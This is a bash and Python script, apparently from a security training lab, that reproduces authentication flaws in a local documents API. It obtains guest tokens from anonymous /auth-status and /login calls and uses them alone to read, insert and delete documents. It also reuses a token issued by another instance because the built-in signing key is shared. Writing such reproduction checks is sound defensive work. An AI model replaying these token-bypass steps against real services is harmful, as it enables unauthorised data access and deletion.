#!/usr/bin/env bash
# 脆弱な main ブランチで、3つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# トークンは自分で作らない。アプリ自身の発行口（/auth-status・/login）が返したものだけを使う。
set -euo pipefail

cd "$(dirname "$0")/.."
KEY_URL="http://127.0.0.1:${LAB_PORT:-26280}"
OPEN_URL="http://127.0.0.1:${LAB_OPEN_PORT:-26281}"
PASS_URL="http://127.0.0.1:${LAB_PASS_PORT:-26282}"
DEMO_API_KEY="${LAB_DEMO_API_KEY:-lab-demo-api-key-2f9c41}"
export KEY_URL OPEN_URL PASS_URL DEMO_API_KEY

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 1
  fi
done

echo "=== [0] Waiting for the three lab services (api_key_only / open / password) ==="
python3 - <<'PY'
import json, os, sys, time, urllib.request

targets = {"KEY_URL": "api_key_only", "OPEN_URL": "open", "PASS_URL": "password"}
for var, profile in targets.items():
    base = os.environ[var]
    state = "down"
    for _ in range(40):
        try:
            with urllib.request.urlopen(base + "/ready", timeout=2) as r:
                d = json.loads(r.read().decode("utf-8"))
        except Exception:
            time.sleep(1)
            continue
        if not isinstance(d, dict) or d.get("service") != "jusnity-guest-token-docs-lab":
            state = "other"
            break
        if d.get("profile") == profile and d.get("seed") == "docs-v1":
            state = "ready"
            break
        state = "wrong-profile"
        break
    if state != "ready":
        sys.exit(f"ERROR: {base} is not this lab's '{profile}' service (state={state}). "
                 "Run 'docker compose up -d --build' first, or check LAB_PORT / LAB_OPEN_PORT / LAB_PASS_PORT.")
    print(f"  {profile}: ready at {base}")
PY

echo "=== [1] Layers 1 & 2: the API-key-only service hands out a guest token, and the token replaces the API key ==="
python3 - <<'PY'
import json, os, re, sys, urllib.error, urllib.request

KEY = os.environ["KEY_URL"]
OPEN = os.environ["OPEN_URL"]
API_KEY = os.environ["DEMO_API_KEY"]
JWT_RE = re.compile(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+")


def call(base, method, path, token=None, api_key=None, payload=None):
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(base + path, data=data, method=method)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    if api_key:
        req.add_header("X-API-Key", api_key)
    if data is not None:
        req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            raw, status = r.read().decode("utf-8"), r.status
    except urllib.error.HTTPError as e:
        raw, status = e.read().decode("utf-8"), e.code
    except (urllib.error.URLError, OSError) as e:
        sys.exit(f"FAIL: connection error on {method} {path}: {e}")
    try:
        return status, (json.loads(raw) if raw else None)
    except ValueError:
        return status, raw


def issued_token(body):
    m = JWT_RE.search(json.dumps(body))
    return m.group(0) if m else None


# 対照：何も付けない・誤った API キーは拒否され、正しい API キーは通る
st, _ = call(KEY, "GET", "/documents")
if st != 403:
    sys.exit(f"FAIL: expected 403 without credentials on the API-key-only service, got {st}")
st, _ = call(KEY, "GET", "/documents", api_key="wrong-" + API_KEY)
if st != 403:
    sys.exit(f"FAIL: expected 403 with a wrong API key, got {st}")
st, listing = call(KEY, "GET", "/documents", api_key=API_KEY)
if st != 200 or not isinstance(listing, dict) or not listing.get("documents"):
    sys.exit(f"FAIL: expected the correct API key to list documents, got {st} {listing}")
print("  control: no credentials -> 403, wrong API key -> 403, correct API key -> 200")

secret_doc = next((d for d in listing["documents"] if d.get("source") == "demo_secret.txt"), None)
if secret_doc is None:
    sys.exit("FAIL: the fictional secret memo (demo_secret.txt) is not in the seed data")
st, doc = call(KEY, "GET", f"/documents/{secret_doc['id']}", api_key=API_KEY)
if st != 200 or not isinstance(doc, dict) or not doc.get("text"):
    sys.exit(f"FAIL: could not read the fictional secret memo with the API key, got {st}")
secret_text = doc["text"]

# 層2：API キーを設定した構成でも、認証状態の API とログインの API がゲストトークンを配る
st, status_body = call(KEY, "GET", "/auth-status")
guest = issued_token(status_body)
if st != 200 or not guest:
    sys.exit(f"FAIL: expected /auth-status on the API-key-only service to hand out a token, got {st} {status_body}")
print("REPRODUCED Layer 2: GET /auth-status handed out a signed guest token to an anonymous caller although an API key is configured")
st, login_body = call(KEY, "POST", "/login", payload={"username": "nobody", "password": "anything"})
if st != 200 or not issued_token(login_body):
    sys.exit(f"FAIL: expected /login to hand out a guest token for any input, got {st} {login_body}")
print("REPRODUCED Layer 2: POST /login with a made-up user handed out a guest token too")

# 層1：そのゲストトークンだけで（API キーなし）、一覧・問い合わせ・登録・削除ができる
st, b = call(KEY, "GET", "/documents", token=guest)
if st != 200 or not isinstance(b, dict) or not b.get("documents"):
    sys.exit(f"FAIL: expected the guest token alone to list documents, got {st} {b}")
st, q = call(KEY, "POST", "/query", token=guest, payload={"query": "合言葉"})
if st != 200 or secret_text[:40] not in json.dumps(q, ensure_ascii=False):
    sys.exit(f"FAIL: expected the guest token alone to query the fictional secret memo, got {st} {q}")
print("REPRODUCED Layer 1: the guest token alone (no X-API-Key) listed the documents and queried the fictional secret memo")
st, ins = call(KEY, "POST", "/documents/text", token=guest, payload={"title": "reproduce scratch", "text": "scratch text (fictional)"})
if st != 201 or not isinstance(ins, dict) or not ins.get("id"):
    sys.exit(f"FAIL: expected the guest token alone to insert a document, got {st} {ins}")
st, de = call(KEY, "DELETE", f"/documents/{ins['id']}", token=guest)
if st != 200:
    sys.exit(f"FAIL: expected the guest token alone to delete a document, got {st} {de}")
st, gone = call(KEY, "GET", f"/documents/{ins['id']}", api_key=API_KEY)
if st != 404:
    sys.exit(f"FAIL: expected the deleted document to be gone (404), got {st}")
print("REPRODUCED Layer 1: the guest token alone inserted and then deleted a document")

# 層3の影響：別のインスタンス（完全公開の構成）が発行したゲストトークンも、同じ組み込みの署名鍵なので通る
st, open_status = call(OPEN, "GET", "/auth-status")
open_guest = issued_token(open_status)
if st != 200 or not open_guest:
    sys.exit(f"FAIL: expected the fully open service to hand out a guest token, got {st}")
st, b = call(KEY, "GET", "/documents", token=open_guest)
if st != 200:
    sys.exit(f"FAIL: expected a guest token from the other (fully open) instance to be accepted, got {st}")
print("REPRODUCED Layer 3 (effect): a guest token handed out by a different, fully open instance was accepted by the API-key-only service")
PY

echo "=== [2] Layer 3: the API-key-only profile starts with no signing secret (falls back to the built-in key) ==="
probe_start() {
  # $1: service, $2: label。署名鍵を空にした一時コンテナを起動し、起動したか拒否されたかを出力する
  local svc="$1" name="jusnity-guest-token-lab-probe-$$-${RANDOM}-$2" state="undetermined"
  if ! docker compose run -d --no-deps --name "$name" -e LAB_TOKEN_SECRET= "$svc" >/dev/null 2>&1; then
    echo "run-failed"
    return 0
  fi
  for _ in $(seq 1 30); do
    local st
    st="$(docker inspect -f '{{.State.Status}}' "$name" 2>/dev/null || echo missing)"
    if [[ "$st" == "exited" || "$st" == "dead" ]]; then
      state="refused"
      break
    fi
    if [[ "$st" == "running" ]] && docker exec "$name" python3 -c 'import urllib.request; urllib.request.urlopen("http://127.0.0.1:8000/ready", timeout=2)' >/dev/null 2>&1; then
      state="started"
      break
    fi
    sleep 1
  done
  docker rm -f "$name" >/dev/null 2>&1 || true
  echo "$state"
}

key_state="$(probe_start docs-key key)"
if [[ "$key_state" != "started" ]]; then
  echo "FAIL: expected the API-key-only profile to start without LAB_TOKEN_SECRET, got '${key_state}'" >&2
  exit 1
fi
echo "REPRODUCED Layer 3: API-key-only profile with an empty LAB_TOKEN_SECRET started (it silently uses the built-in signing key)"
pass_state="$(probe_start docs-pass pass)"
if [[ "$pass_state" != "refused" ]]; then
  echo "FAIL: expected the password profile to refuse to start without LAB_TOKEN_SECRET, got '${pass_state}'" >&2
  exit 1
fi
echo "  for contrast: the password profile with an empty LAB_TOKEN_SECRET refused to start (only that profile is checked)"

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
